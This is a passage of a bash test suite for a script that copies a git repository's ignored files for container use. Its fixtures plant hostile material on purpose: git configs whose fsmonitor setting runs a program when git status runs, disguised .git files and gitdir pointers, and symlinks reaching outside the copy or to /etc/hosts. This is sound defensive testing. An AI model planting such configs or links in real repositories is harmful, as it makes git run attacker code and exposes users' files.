world own_worktrees; mkdir -p "$O/.claude/worktrees"; g "$O" worktree add -q .claude/worktrees/x -b wt-x; g "$O" worktree add -q .claude/worktrees/y -b wt-y
printf 'gitdir: ../../../.git/worktrees/y\n' > "$O/.claude/worktrees/y/.git"; printf 'x\n' > "$O/.claude/beside"
make
stands "own_worktrees: the original's own"
is "own_worktrees: of them nothing is said" " x" "$(said) $(cat "$C/.claude/beside")"

# Many folders with few ignored files in each, as Python leaves them, one with a hole
# in it. Not a process for each step of each: 3,000 took 26 s.
world many_folders; for (( i = 0; i < 120; i++ )); do mkdir -p "$O/pkg/$i/node_modules/deep"; for (( f = 0; f <= i % 3; f++ )); do printf '%s\n' "$i" > "$O/pkg/$i/node_modules/$f"; printf '%s\n' "$i" > "$O/pkg/$i/$f.env"; done; done
git init -q "$O/pkg/7/node_modules/repo"; mkdir "$TMP/stubdir"; printf '#!/bin/sh\necho x >> "%s"\nexec "%s" "$@"\n' "$TMP/mkdirs" "$(command -v mkdir)" > "$TMP/stubdir/mkdir"; chmod +x "$TMP/stubdir/mkdir"
WAS="$PATH"; PATH="$TMP/stubdir:$PATH"; make; PATH="$WAS"
stands "many_folders"
is "many_folders: all of it is there" "$(cd "$O" && find pkg -path pkg/7/node_modules/repo -prune -o -print | LC_ALL=C sort)" "$(cd "$C" && find pkg | LC_ALL=C sort)"
(( $(wc -l < "$TMP/mkdirs") < 30 )) && pass "many_folders: folders are made many at once" || fail "many_folders: mkdir ran $(wc -l < "$TMP/mkdirs") times"

# One big folder is shared out as well; it is made anew then, down to a few levels, and
# has to look as before: modes, folders with nothing in them, and one that is a link.
world big_folder; mkdir -p "$O/node_modules/a/lib/deep/er" "$O/node_modules/empty" "$O/node_modules/ro/x" "$O/node_modules/.bin" "$O/ignored/none"
for (( i = 0; i < 40; i++ )); do printf '%s\n' "$i" > "$O/node_modules/a/$i"; printf '%s\n' "$i" > "$O/node_modules/a/lib/deep/er/$i"; done
ln -s ../../../a.txt "$O/node_modules/ro/x/up"; ln -s ../a "$O/node_modules/.bin/a"; ln -s a "$O/node_modules/b"; printf 'x\n' > "$O/node_modules/-n"
chmod 700 "$O/node_modules" "$O/node_modules/a/lib"; chmod 555 "$O/node_modules/ro/x" "$O/node_modules/ro"; chmod 750 "$O/node_modules/empty"; chmod 444 "$O/node_modules/a/1"
make
stands "big_folder"
listed() { (cd "$1" && find node_modules ignored | LC_ALL=C sort | while IFS= read -r f; do if [[ -L "$f" ]]; then printf 'link %s\n' "$f"; else printf '%s %s\n' "$(p_stat_mode "$f")" "$f"; fi; done); }
is "big_folder: each name in it, with its mode" "$(listed "$O")" "$(listed "$C")"
is "big_folder: links in it" "../a a ../../../a.txt" "$(readlink "$C/node_modules/.bin/a") $(readlink "$C/node_modules/b") $(readlink "$C/node_modules/ro/x/up")"
is "big_folder: and all that is in the files" "" "$(diff -r "$O/node_modules/a" "$C/node_modules/a" 2>&1)"
chmod 755 "$O/node_modules/ro" "$O/node_modules/ro/x"
# A folder that nobody may write to, and that the default branch does not ignore.
world ro_elsewhere; g "$O" checkout -qb feat/x; commit_in "$O" .gitignore '/cache/
*.env'; mkdir -p "$O/cache/mod"; printf 'x\n' > "$O/cache/mod/1"; chmod 555 "$O/cache/mod" "$O/cache"
make
stands "ro_elsewhere: a folder nobody may write to, which main does not ignore"
no_file "ro_elsewhere: it is not in the copy" cache
chmod 755 "$O/cache" "$O/cache/mod"

# GNU's chmod -R follows a link that it is given by name.
gnu_chmod="$(command -v gchmod)" || { ! chmod --version >/dev/null 2>&1 || gnu_chmod="$(command -v chmod)"; }
if [[ -n "$gnu_chmod" ]]; then
  world chmod_link; g "$O" checkout -qb feat/x; commit_in "$O" .gitignore '/data
/one
*.env'; mkdir -p "$TMP/orig/kept/sub"; printf 'x\n' > "$TMP/orig/kept/one"; chmod 400 "$TMP/orig/kept/one"; chmod 555 "$TMP/orig/kept/sub" "$TMP/orig/kept"
  ln -s "$TMP/orig/kept" "$O/data"; ln -s "$TMP/orig/kept/one" "$O/one"; WATCH=("$TMP/orig/kept"); mkdir "$TMP/gnu"; ln -s "$gnu_chmod" "$TMP/gnu/chmod"
  WAS="$PATH"; PATH="$TMP/gnu:$PATH"; make; PATH="$WAS"
  stands "chmod_link: links that main does not ignore, with GNU's chmod"
  is "chmod_link: what they lead to has its modes" "400 555 555" "$(p_stat_mode "$TMP/orig/kept/one") $(p_stat_mode "$TMP/orig/kept/sub") $(p_stat_mode "$TMP/orig/kept")"
  chmod 755 "$TMP/orig/kept" "$TMP/orig/kept/sub"
else skip "chmod_link: no GNU chmod here"; fi

# A name that is a pattern for a shell.
world star; printf '\\*\n' >> "$O/.git/info/exclude"; mkdir "$O/odd"; for f in '*' 'odd/*' odd/untracked '.git/hooks/*'; do printf '%s\n' "$f" > "$O/$f"; done
make
stands "star: a file named *"
is "star: it is there, the one beside it is not, and nothing is said" "* odd/* .git/hooks/* * " "$(cat "$C/*" "$C/odd/*" "$S/hooks/*" | tr '\n' ' ')$(ls -A "$C/odd") $(said)"

# A path can be longer than the system takes at once. Where the copy's own is shorter, what
# lies there comes: a whole folder, and a single file that git names.
world long_path; mkdir -p "$TMP/orig/$(printf 'p%.0s' {1..200})/$(printf 'q%.0s' {1..200})"; mv "$O" "$TMP/orig"/p*/q*/; O="$(echo "$TMP/orig"/p*/q*/long_path)"
max="$(getconf PATH_MAX / 2>/dev/null)" || max=4096
for f in ignored mixed; do
  ( mkdir "$O/$f"; cd "$O/$f" || exit; n=$(( ${#O} + 10 )); while (( n <= max + 100 )); do printf 'x\n' > 1.env; printf 'x\n' > 2.txt; mkdir "$(printf 'd%.0s' {1..100})"; cd ./d* || exit; n=$(( n + 101 )); done; printf 'x\n' > last.env; printf 'x\n' > last.txt; chmod 700 . ) 2>/dev/null
done
want="$(cd "$O" && find ignored mixed ! -path 'mixed/*.txt' | LC_ALL=C sort)"
[[ ! -e "$O/$(tail -n 1 <<< "$want")" && "$want" == *last.env* ]] || fail "long_path: the premise, a path beyond $max"
make
stands "long_path"
is "long_path: all of it is there, and nothing is said" "" "$(diff <(printf '%s\n' "$want") <(cd "$C" && find ignored mixed | LC_ALL=C sort) | tr -s d)$(said)"
is "long_path: with its mode" 700 "$(p_stat_mode "$C/$(sed -n 's,/last.txt$,,p' <<< "$want")")"

# What the original ignores is not always what the default branch does.
world ignored_elsewhere; commit_in "$O" kept.env ours; commit_in "$O" 'data/x' ours; g "$O" push -q origin main; g "$O" checkout -qb feat/x
g "$O" rm -q --cached kept.env data/x; commit_in "$O" .gitignore '/cache/
*.env
/data
/link'; mkdir "$O/cache"; printf 'x\n' > "$O/cache/1"; printf 'mine\n' > "$O/kept.env"; rm -rf "${O:?}/data"; mkdir "$TMP/victim"; printf 'safe\n' > "$TMP/victim/x"; ln -s "$TMP/victim" "$O/data"
make
stands "ignored_elsewhere: a feature branch ignores more than main does"
no_file "ignored_elsewhere: a file main does not ignore stays out" cache
[[ "$(said)" == NOTE:*cache* ]] && pass "ignored_elsewhere: which is said" || fail "ignored_elsewhere: which is said: $(said)"
is "ignored_elsewhere: a file main has is main's" "ours ours" "$(cat "$C/kept.env") $(cat "$C/data/x")"
is "ignored_elsewhere: nothing was written through a link" "safe" "$(cat "$TMP/victim/x")"

world launcher_dir; printf '/.ai-containers/\n' >> "$O/.git/info/exclude"; mkdir -p "$O/.ai-containers/home"; printf 'x\n' > "$O/.ai-containers/runme.sh"
make
stands "launcher_dir"
[[ -d "$C/.ai-containers" && -z "$(ls -A "$C/.ai-containers")" ]] && pass "launcher_dir: an empty one is there" || fail "launcher_dir: $(ls -A "$C/.ai-containers" 2>&1)"
commit_in "$O" .ai-containers/runme.sh tracked; g "$O" push -q origin main
make
stands "launcher_dir: with a file the project tracks"
is "launcher_dir: that is there, and nothing beside it" "runme.sh tracked" "$(ls -A "$C/.ai-containers") $(cat "$C/.ai-containers/runme.sh")"

# What git takes for a repository on its way up from any folder: one in an ignored folder has
# settings that a container wrote, and an editor on the host starts git in there. By names that
# this disk or the copy's takes for git's; with links; with a commondir; and one that ignored
# files make with those that the branch has.
gitlike() {  # <folder> <HEAD> [<objects> <refs>]: with settings that start a program at git status
  mkdir -p "$1"; printf 'ref: refs/heads/main\n' > "$1/$2"; [[ -z "${3:-}" ]] || mkdir -p "$1/$3" "$1/$4"
  printf '[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = %s\n' "$TMP/bin/spy" > "$1/config"
}
world gitlikes; commit_in "$O" mixed/HEAD 'ref: refs/heads/main'; commit_in "$O" mixed/refs/keep x; commit_in "$O" half/HEAD 'ref: refs/heads/main'; g "$O" push -q origin main; printf '/mixed/objects/\n/mixed/config\n/half/commondir\n/half/config\n' >> "$O/.git/info/exclude"
i="$O/ignored"; gitlike "$i/plain" HEAD objects refs; gitlike "$i/small" head Objects REFS; gitlike "$i/long_s" HEAD object$'\u017f' ref$'\u017f'; gitlike "$i/linked" H objects refs; rm -f "${i:?}/linked/H"; ln -s refs/heads/main "$i/linked/HEAD"
gitlike "$i/links" HEAD; mkdir "$i/there"; ln -s ../there "$i/links/objects"; ln -s nowhere "$i/links/refs"; gitlike "$i/common" HEAD; mv "$i/common/config" "$i/common/config.worktree"; printf '../store\n' > "$i/common/commondir"; gitlike "$i/store" H objects refs; rm -f "${i:?}/store/H"; printf '[extensions]\n\tworktreeConfig = true\n' >> "$i/store/config"
gitlike "$i/files" HEAD; for f in objects refs; do printf 'x\n' > "$i/files/$f"; chmod +x "$i/files/$f"; done; gitlike "$O/mixed" HEAD objects refs; gitlike "$O/half" HEAD; printf '../ignored/store\n' > "$O/half/commondir"; mkdir "$i/none"; printf 'x\n' | tee "$i/none/HEAD" "$i/none/objects" > "$i/beside"
make
while IFS= read -r f; do ( cd "$f" && GIT_CONFIG_GLOBAL=/dev/null git status ) >/dev/null 2>&1; done < <(find "$C" -name .git -prune -o -type d -print)
unspied "gitlikes: git status in no folder of the copy runs anything"
is "gitlikes: they are not there, what is none is, and the first is said" "0 beside none store there HEAD HEAD refs NOTE: not in the copy, since they are repositories of their own: ignored/common and $([[ "$O/.git" -ef "$O/.GIT" ]] && echo 6 || echo 4) more WARNING: not in the copy, since git on the host would have taken it, or by it a folder of the branch's, for a repository, with settings that a container can have written: half/commondir and 3 more " "$RC $(cd "$C/ignored" && for f in *; do [[ "$f" == @(small|long_s) ]] || printf '%s ' "$f"; done; cd ../half && printf '%s ' *; cd ../mixed && printf '%s ' *)$(said)"
# The branch itself can have one, file by file. A copy has it, as any clone, and says so.
world tracked_repo; gitlike "$O/deep/srv" HEAD objects refs; for f in objects refs; do : > "$O/deep/srv/$f/keep"; done; mkdir "$O/names"; for f in HEAD objects; do printf 'x\n' > "$O/names/$f"; done; g "$O" add -f .; g "$O" commit -qm srv; g "$O" push -q origin main
make
is "tracked_repo: there is a copy, with all of it" "0 HEAD config objects refs " "$RC $(ls "$C/deep/srv" | LC_ALL=C sort | tr '\n' ' ')$(c status --porcelain)"
[[ "$(said)" == "WARNING: the branch, as it is on this machine, has folders that git takes for repositories (1), "*"was not asked: deep/srv " ]] && pass "tracked_repo: which is said" || fail "tracked_repo: which is said: $(said)"
for i in a b c; do cp -R "$O/deep/srv" "$O/deep/$i"; done; g "$O" add -f .; g "$O" commit -qm more; g "$O" push -q origin main
make
[[ "$(said)" == "WARNING: the branch, as it is on this machine, has folders that git takes for repositories (4), "*"; the first three: deep/a, deep/b, deep/c " ]] && pass "tracked_repo: of four, how many and the first three" || fail "tracked_repo: of four, how many and the first three: $(said)"

# A link that leads there by another: to the folder that the original is in, through one that
# stays because it leads elsewhere, or up again behind a name that is a link.
world by_another; m="$O/node_modules"; mkdir -p "$m/deep/dir" "$OUTSIDE/way"; ln -s "$O" "$OUTSIDE/way/in"; ln -s "$TMP/orig" "$m/up"; ln -s up/by_another/a.txt "$m/back"; ln -s / "$m/root"
ln -s "$OUTSIDE/way" "$m/out"; ln -s out/in/a.txt "$m/through"; ln -s "$OUTSIDE" "$m/deep/dir/a"; ln -s a/../orig/by_another/a.txt "$m/deep/dir/b"; ln -s deep/dir "$m/fine"; ln -s ../../fine/a "$m/deep/dir/also"; ln -s .. "$m/deep/dir/parent"
make
stands "by_another"
is "by_another: none leads there, the others are as they were" ".. ../../fine/a $OUTSIDE $OUTSIDE/way deep/dir up/by_another/a.txt" "$(find "$C/node_modules" -type l -exec readlink {} + | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
is "by_another: which is said" 1 "$(grep -c '^NOTE: ignored links into the original are not in the copy, nor to a folder above it: node_modules/.* and 3 more$' "$TMP/err")"
is "by_another: nothing in the copy reaches the original" "" "$(cd "$C" && find . -name .git -prune -o -type l -print | while IFS= read -r f; do [[ ! "$f" -ef "$O/a.txt" && ! "$f/a.txt" -ef "$O/a.txt" && ! "$f/by_another" -ef "$O" ]] || printf '%s ' "$f"; done)"

# The same where no link leaves the copy, so that only the text of this one tells it.
world by_a_name; mkdir -p "$O/node_modules/deep/dir"; ln -s ../../.. "$O/node_modules/deep/dir/top"; ln -s top/../../../orig/by_a_name/a.txt "$O/node_modules/deep/dir/b"; ln -s ../dir "$O/node_modules/deep/dir/fine"
make
stands "by_a_name"
is "by_a_name: a step up behind a name that is a link" "0 fine top NOTE: ignored links into the original are not in the copy, nor to a folder above it: node_modules/deep/dir/b " "$RC $(ls "$C/node_modules/deep/dir" | LC_ALL=C sort | tr '\n' ' ')$(said)"

# And by a tracked link to a file, which nobody can enter.
world by_a_file; ln -s "$O/a.txt" "$O/tracked"; ln -s a.txt "$O/fine"; ln -s /usr/bin/env "$O/far"; g "$O" add tracked fine far; g "$O" commit -qm links; g "$O" push -q origin main; mkdir "$O/ignored"; ln -s ../tracked "$O/ignored/l"; ln -s ../fine "$O/ignored/m"; ln -s ../far "$O/ignored/n"; ln -s ../nowhere "$O/ignored/o"; ln -s l "$O/ignored/p"; ln -s q "$O/ignored/q"
make
is "by_a_file: what leads into the original by a link to a file" "0 m n o q NOTE: ignored links into the original are not in the copy, nor to a folder above it: ignored/l and 1 more " "$RC $(ls "$C/ignored" | tr '\n' ' ')$(said)"

# A text that ends in a line end is another one than the same without it, and what is there by the shorter
# name says nothing of where the link leads. (A Mac's readlink prints both alike.)
world by_a_line; nl=$'\n'; mkdir "$TMP/lines"; printf 'x\n' > "$TMP/lines/x"; ln -s "$O/a.txt" "$TMP/lines/x$nl"; ln -s "x$nl" "$TMP/lines/step"
mkdir "$O/ignored"; ln -s "$TMP/lines/x$nl" "$O/ignored/l"; ln -s "$TMP/lines/step" "$O/ignored/m"; ln -s "$TMP/lines/x" "$O/ignored/n"; ln -s "../a.txt$nl" "$O/ignored/o"
make
is "by_a_line: what leads into the original by a text with a line end" "0 n o NOTE: ignored links into the original are not in the copy, nor to a folder above it: ignored/l and 1 more " "$RC $(ls "$C/ignored" | tr '\n' ' ')$(said)"
is "by_a_line: the others have the text that they had" "$(readlink -n "$O/ignored/o" | od -c)" "$(readlink -n "$C/ignored/o" | od -c)"
# Two of which it cannot be told: a text that the system takes, but not together with the folder it stands in, and
# a chain of links that is longer than anybody follows here. Both lead there. A short chain to something else stays.
world by_a_long_way; most=$(( $(getconf PATH_MAX /) - 1 )); mkdir "$O/ignored" "$TMP/chain"; way=../../../../orig/by_a_long_way/a.txt
ln -s "$(printf './%.0s' $(seq 1 $(( (most - ${#way}) / 2 ))))$way" "$O/ignored/a"
for (( i = 1; i < 25; i++ )); do ln -s "$(( i + 1 ))" "$TMP/chain/$i"; done; ln -s "$O/a.txt" "$TMP/chain/25"; ln -s "$TMP/chain/1" "$O/ignored/b"
printf 'x\n' > "$TMP/chain/end"; ln -s end "$TMP/chain/e2"; ln -s e2 "$TMP/chain/e1"; ln -s "$TMP/chain/e1" "$O/ignored/c"
ln -s "$TMP/chain/r1" "$O/ignored/d"; ln -s r2 "$TMP/chain/r1"; ln -s r3 "$TMP/chain/r2"; ln -s r1 "$TMP/chain/r3"     # in a circle, so nowhere
[[ "$TMP/chain/1" -ef "$O/a.txt" ]] || fail "by_a_long_way: the premise, the chain can be followed"
make
is "by_a_long_way: neither is in the copy, and why is said" "0 c d WARNING: ignored links are not in the copy of which nobody can tell whether they lead into the original, since their way is too long, or goes through 20 links or more: ignored/a and 1 more " "$RC $(ls "$C/ignored" | tr '\n' ' ')$(said)"
is "by_a_long_way: the short chain leads where it did" x "$(cat "$C/ignored/c")"
# A program of the user's own, which leads into the original by a text with a line end: it does not run. (Only a Mac's
# readlink can make this one red, and the find before the 200 links above, too; no other prints both texts alike.)
world line_program; mkdir "$O/aaa"; printf '#!/bin/sh\necho "$0" >> "%s"\ncat\n' "$TMP/ran" > "$O/aaa/s.sh"; chmod +x "$O/aaa/s.sh"; commit_in "$O" .gitattributes '*.up filter=up'; commit_in "$O" b.up small; g "$O" add aaa; g "$O" commit -qm s; g "$O" push -q origin main
mkdir "$TMP/lines/bin"; printf '#!/bin/sh\ncat\n' > "$TMP/lines/bin/x"; chmod +x "$TMP/lines/bin/x"; ln -s "$O/aaa/s.sh" "$TMP/lines/bin/x$nl"; ln -s "x$nl" "$TMP/lines/bin/prog"
globally filter.up.smudge "$TMP/lines/bin/prog"; rm -f "${TMP:?}/ran"
make
[[ ! -e "$TMP/ran" ]] && pass "by_a_line: a filter's program that leads into the original does not run" || fail "by_a_line: a filter's program in the original ran"
is "by_a_line: there is a copy, and it says so, and of what" "0 1" "$RC $(grep -c "^NOTE: the filter up did not run, since .*names something in the repository, which a container can have written: $TMP/lines/bin/prog\\." "$TMP/err")"

# An ignored file or link by a name that a disk or git takes for .git, in a folder that has
# tracked files as well, so that it is copied by its name. What it leads to can lie in the
# original's own .git. A Mac's disk makes .git of .GIT, and Windows' has git~1 for it.
asks_all() {  # runs git in each folder of the copy, as an editor or a prompt does
  local f; rm -f "${TMP:?}/ran"
  while IFS= read -r -d '' f; do ( cd "$f" && export GIT_CONFIG_GLOBAL=/dev/null && git status; git diff ) >/dev/null 2>&1 </dev/null; done < <(find "$C" -name .git -prune -o -type d -print0)
}
# Each of these once as it is; once beside many files that the branch has, for a list of these is
# more than a pipe holds; and once with all that looks on the way there taken out of the script,
# so that the last look alone has to find it.
beside() {  # <|_many|_alone>
  [[ "$1" == _many ]] || return 0
  local i; i="$(git -C "$O" rev-parse HEAD:a.txt)"
  awk -v b="$i" 'BEGIN { for (i = 0; i < 20000; i++) printf "100644 blob %s\tz/%d/%d\n", b, i % 20, i }' | git -C "$O" update-index --index-info && g "$O" checkout-index -q -f -a && g "$O" commit -qm many
}
looked() {
  local i f
  world "dot_git_in_part$1"; beside "$1"; for f in dist out fold; do printf '%s/*\n!%s/keep\n' "$f" "$f" >> "$O/.gitignore"; commit_in "$O" "$f/keep"; done; g "$O" commit -qam rules; g "$O" push -q origin main
  i="$O/.git/git-crypt/x"; mkdir -p "$O/.git/git-crypt/keys" "$O/.git/lfs/objects/ab/cd"; printf 'key\n' > "$O/.git/git-crypt/keys/default"; git init -q --bare "$i"; cp -Rp "$i" "$O/.git/lfs/objects/ab/cd/x"
  for f in "$i" "$O/.git/lfs/objects/ab/cd/x"; do git config --file "$f/config" core.bare false; git config --file "$f/config" core.worktree /; git config --file "$f/config" core.fsmonitor "$TMP/bin/spy"; done
  git config --file "$O/.git/config" core.ignoreCase false; printf 'gitdir: ../.git/git-crypt/x\n' | tee "$O/dist/.GIT" "$O/dist/git~1" "$O/dist/.g"$'\xe2\x80\x8c'"it" > "$O/dist/.gIt "; printf 'x\n' > "$O/dist/kept"
  ln -s ../.git/git-crypt/x "$O/out/.Git"; mkdir "$O/fold/.GIT"; printf 'ref: refs/heads/main\n' > "$O/fold/.GIT/HEAD"; printf '../../.git/git-crypt/x\n' > "$O/fold/.GIT/commondir"
  make
  asks_all; unspied "dot_git_in_part$1: git in no folder of the copy runs anything"
  stands "dot_git_in_part$1"
  is "dot_git_in_part$1: none is there, the rest is" "keep kept keep keep default" "$(cd "$C" && for f in dist out fold .git/git-crypt/keys; do ls -A "$f"; done | tr '\n' ' ' | sed 's/ $//')"
  is "dot_git_in_part$1: nor what they led to" "" "$(cd "$C/.git" && find git-crypt lfs ! -type d ! -path git-crypt/keys/default 2>/dev/null)"
  [[ "$(said)" == *'WARNING: not in the copy, since git on the host would have taken it, '* ]] && pass "dot_git_in_part$1: which is said" || fail "dot_git_in_part$1: which is said: $(said)"

  # A folder that is no repository in the branch, and becomes one by an ignored file further down:
  # by its refs, or by its objects.
  world "completed$1"; beside "$1"; printf 'x/refs/heads/m\ny/refs/heads/\n/z/refs/\n/o/objects/\n' >> "$O/.gitignore"
  for f in v x y z o; do gitlike "$O/$f" HEAD objects refs; rmdir "${O:?}/${f:?}/objects" "${O:?}/${f:?}/refs"; [[ "$f" == o ]] || commit_in "$O" "$f/objects/keep"; done
  commit_in "$O" o/refs/heads/.keep; g "$O" add -f v x y z o .gitignore; g "$O" commit -qm half; g "$O" push -q origin main
  mkdir -p "$O/v/refs/deep" "$O"/{x,y,z}/refs/heads "$O/o/objects/aa"; for f in v/refs/deep/a.env x/refs/heads/m y/refs/heads/m z/refs/heads/m o/objects/aa/b; do printf 'x\n' > "$O/$f"; done
  make
  asks_all; unspied "completed$1: git in no folder of the copy runs anything"
  stands "completed$1"
  is "completed$1: what the branch has is there, and nothing beside it" "" "$(diff <(git -C "$O" ls-tree -r --name-only origin/main | LC_ALL=C sort) <(cd "$C" && find . -name .git -prune -o ! -type d -print | sed 's,^\./,,' | LC_ALL=C sort))"
  [[ "$(said)" == "WARNING: not in the copy, since git on the host would have taken it, or by it a folder of the branch's, "*" and 4 more " ]] && pass "completed$1: which is said" || fail "completed$1: which is said: $(said)"
  # One that is a repository in the branch already gets no settings that were not there.
  world "settings_added$1"; beside "$1"; printf '/s/config\n' >> "$O/.gitignore"; gitlike "$O/s" HEAD objects refs; mv "$O/s/config" "$O/kept.env"; mkdir "$O/s/refs/heads"; for f in objects/keep refs/heads/.keep; do : > "$O/s/$f"; done
  g "$O" add -f s .gitignore; g "$O" commit -qm server; g "$O" push -q origin main; mv "$O/kept.env" "$O/s/config"
  make
  asks_all; unspied "settings_added$1: git in no folder of the copy runs anything"
  is "settings_added$1: they are not there, and both are said" "0 HEAD objects refs 1 1" "$RC $(ls "$C/s" | LC_ALL=C sort | tr '\n' ' ')$(grep -c '^WARNING: the branch, as it is on this machine, has folders that git takes for repositories (1)' "$TMP/err") $(grep -c '^WARNING: not in the copy, since git on the host would have taken it, .*: s/config$' "$TMP/err")"
  [[ "$(said)" != *'repositories of their own'* ]] && pass "settings_added$1: and nothing else of the folder" || fail "settings_added$1: and nothing else of the folder: $(said)"

  # What other version controls have goes by settings and programs of its own, too. Wherever it is
  # ignored, as a whole, in a folder like that, by its own list, or by letters that a Mac folds.
  world "another$1"; beside "$1"; printf '.hg/\n/some/*\n!/some/keep\n' >> "$O/.gitignore"; commit_in "$O" some/keep; commit_in "$O" .svn/theirs; g "$O" add .gitignore; g "$O" commit -qm rules; g "$O" push -q origin main
  for f in .hg .jj ignored/.svn ignored/a/CVS some/.JJ $'some/.\xc5\xbfvn' ignored/cvs ignored/x.hg; do mkdir -p "$O/$f"; printf 'x\n' > "$O/$f/hgrc"; done; printf '*\n' > "$O/.jj/.gitignore"; printf 'x\n' > "$O/some/_darcs"
  make
  stands "another$1"
  is "another$1: only what the branch has is there, and what is none" ".svn/theirs ignored/cvs/hgrc ignored/x.hg/hgrc some/keep" "$(cd "$C" && find .hg .jj .svn ignored some ! -type d 2>/dev/null | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"
  is "another$1: which is said" 1 "$(grep -c '^NOTE: not in the copy, since they belong to another version control than git: .* and 6 more$' "$TMP/err")"
  is "another$1: once" 0 "$(grep -c 'only a list of their own hides' "$TMP/err")"
}
looked ""
LIMIT=600 looked _many
changed_script -e 's/^    if \[\[ -n "\$HOLES" \]\]; then$/    if false; then/' -e 's/^  \[\[ -z "\$HOLES" \]\] || ! no_gits "\$1" || {/  true || {/' -e 's/^    ! is_free "\$p\/\.git" || git_takes "\$p" || continue$/    continue/' -e 's/^    way="\$p" top=""$/    continue/'
looked _alone
script_again
# The same for the copy's own .git: a thing of each kind that does not belong there, put into it
# just before the last look.
strange() {  # <commands>: with a copy-make.sh that runs these in the copy then
  printf '%s\n' "$1" > "$TMP/strange"; changed_script -e "s|^  last_look\$|  source '$TMP/strange'; last_look|"
  make; script_again
}
world strange; for f in lib lib2 lib3; do g "$O" submodule add -q "$TMP/remote/leaf0.git" "$f"; done; g "$O" commit -qm libs; g "$O" push -q origin main
h="$(printf '%064d' 0)"; belong=(evil info/evil logs/evil objects/evil objects/ab/"${h:2:38}" objects/pack/x.evil objects/pack/a.b.pack objects/pack/in/x.pack lfs/evil lfs/objects/zz lfs/objects/00/evil lfs/objects/00/00/evil lfs/objects/00/00/in/x git-crypt/evil git-crypt/keys/a.b git-crypt/keys/in/x worktrees/w/HEAD commondir modules/lib/evil modules/evil/config $'info/two\nlines')
{ printf 'cd "$DEST/.git"\nfor f in'; printf ' %q' "${belong[@]}"; printf '; do case "$f" in */*) mkdir -p "${f%%/*}" ;; esac; echo x > "$f"; done\n'
  printf 'mkdir -p refs/r/objects refs/r/refs git-crypt/keys lfs/objects/00/00; mkfifo refs/pipe; ln -s /etc/hosts refs/link; : > refs/r/HEAD; : > lfs/objects/00/00/%s; : > git-crypt/keys/fine; cd /\n' "$h"; } > "$TMP/strange.all"
strange "$(cat "$TMP/strange.all")"
got=""; for f in "${belong[@]}" refs/pipe refs/link refs/r/HEAD; do [[ ! -e "$C/.git/$f" && ! -L "$C/.git/$f" ]] || got+=" $f"; done
is "strange: nothing that does not belong into .git stays there" "0 " "$RC$got "
is "strange: and what does is there" "1 ./fine" "$(find "$C/.git/lfs/objects" -type f | wc -l | tr -d ' ') $(cd "$C/.git/git-crypt/keys" && find . -type f)"
is "strange: which is said" 1 "$(grep -c '^WARNING: not in the copy, since it was in .git, and is nothing that belongs there: .* and [12][0-9] more$' "$TMP/err")"
stands "strange: git has all that it needs" 'HEAD|.|main' 'HEAD|lib|-' 'HEAD|lib2|-' 'HEAD|lib3|-'
# And the files by which a submodule's folder names its git directory: with another in it, with a
# second line, and as a link; and one where the branch has none.
strange 'printf "gitdir: %s\n" "../.git/lfs" > "$DEST/lib/.git"; printf "x\n" >> "$DEST/lib2/.git"; mv "$DEST/lib3/.git" "$DEST/lib3/was"; ln -s was "$DEST/lib3/.git"; mkdir "$DEST/new"; cp "$DEST/lib3/was" "$DEST/new/.git"; cp "$DEST/lib3/was" "$DEST/lib3/GIT~1"'
is "strange: no .git that this script did not write" "0 0 1" "$RC $(ls -d "$C"/{lib,lib2,lib3,new}/.git "$C/lib3/GIT~1" 2>/dev/null | wc -l | tr -d ' ') $(grep -c "^WARNING: not in the copy, since git on the host would have taken it, .* and 4 more$" "$TMP/err")"
# A submodule that is like a repository in its uppermost folder: git finds the .git there first.
world like_one; clone "$TMP/world.git" "$TMP/like"; gitlike "$TMP/like" HEAD objects refs; for f in objects refs; do : > "$TMP/like/$f/keep"; done; g "$TMP/like" add -f HEAD objects refs; g "$TMP/like" commit -qm like; git init -q --bare "$TMP/remote/like.git"; g "$TMP/like" push -q "$TMP/remote/like.git" main; g "$O" submodule add -q "$TMP/remote/like.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; printf 'x\n' > "$O/lib/1.env"
make
is "like_one: a submodule with HEAD, objects and refs has its ignored files, and nothing is said" "0 x " "$RC $(cat "$C/lib/1.env" 2>&1) $(said)"
# And one that lies in a folder like that.
world in_one; gitlike "$O/srv" HEAD objects refs; for f in objects refs; do : > "$O/srv/$f/keep"; done; g "$O" add -f srv; g "$O" commit -qm srv; g "$O" submodule add -q "$TMP/remote/leaf0.git" srv/sub; g "$O" commit -qm sub; g "$O" push -q origin main
make
is "in_one: a submodule in a folder that is like a repository is whole, and only that folder is said" "0 a.txt a.txt 1 1" "$RC $(ls "$C/srv/sub") $(git -C "$C/srv/sub" ls-files -- a.txt) $(wc -l < "$TMP/err" | tr -d ' ') $(grep -c '^WARNING: the branch, as it is on this machine, has folders that git takes for repositories (1)' "$TMP/err")"
world strange_stays; : > "$O/1.env"
strange 'mv "$DEST/.git/HEAD" "$DEST/.git/refs/was"; ln -s refs/was "$DEST/.git/HEAD"'
refused "strange: a copy whose HEAD is no file" 5 "" "there is no copy, since git has not written .git/HEAD as a file"
strange 'gone() { return 0; }; : > "$DEST/.git/evil"'
refused "strange: what cannot be taken away" 5 "" "there is no copy, since git on the host would take something in it for a repository"

# The same by names that only a Mac's disk takes for these: a long s. There the branch has a
# repository, as any clone of it, and a WARNING says so; elsewhere it is none.
world long_s; gitlike "$O/x" HEAD; for f in $'x/object\xc5\xbf/keep' $'x/ref\xc5\xbf/heads/.keep'; do mkdir -p "$O/${f%/*}"; : > "$O/$f"; done; g "$O" add -f x; g "$O" commit -qm x; g "$O" push -q origin main
make
is "long_s: names that a Mac's disk takes for objects and refs" "0 $([[ -e "$O/x/objects" ]] && echo 1 || echo 0)" "$RC $(grep -c '^WARNING: the branch, as it is on this machine, has folders that git takes for repositories (1).*: x$' "$TMP/err")"
# A path that is as long as it can be, and longer in the copy. Counted without links, as copy-make.sh has it:
# a TMPDIR that leads through one is longer than that, or shorter.
world long_path; f="$(getconf PATH_MAX /)"; i="$(p_realdir "$O")"; ( cd "$O" && while (( ${#i} + 60 < f )); do n="$(printf '%050d' 0)"; mkdir "$n" && cd "$n" || exit 1; i+="/$n"; done; n="$(printf "%0$(( f - ${#i} - 8 ))d" 0)"; mkdir "$n" && cd "$n" && : > a.env )
make
